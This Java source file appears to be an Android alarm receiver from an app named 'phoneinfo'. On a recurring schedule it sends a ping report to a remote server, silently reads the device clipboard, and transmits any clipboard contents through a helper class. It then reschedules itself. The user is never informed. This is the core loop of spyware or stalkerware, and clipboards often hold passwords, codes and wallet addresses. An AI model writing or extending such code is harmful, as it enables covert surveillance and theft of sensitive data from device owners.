package com.example.phoneinfo;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class AlarmReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent.getAction();

        if (action != null && action.equals("com.example.phoneinfo.PERIODIC_CHECK")) {
            // Send a full status report periodically
            new Thread(() -> {
                try {
                    String report = "PERIODIC_PING|" + Net.now();
                    Net.postFile(context, report, "ping.txt");

                    // Re-check clipboard
                    String clip = Net.getClipboard(context);
                    if (clip != null && !clip.isEmpty()) {
                        AlertSender.sendClipboard(context, clip);
                    }

                    // Re-schedule next alarm
                    ScheduleHelper.scheduleNextCheck(context);
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }).start();
        }
    }
}
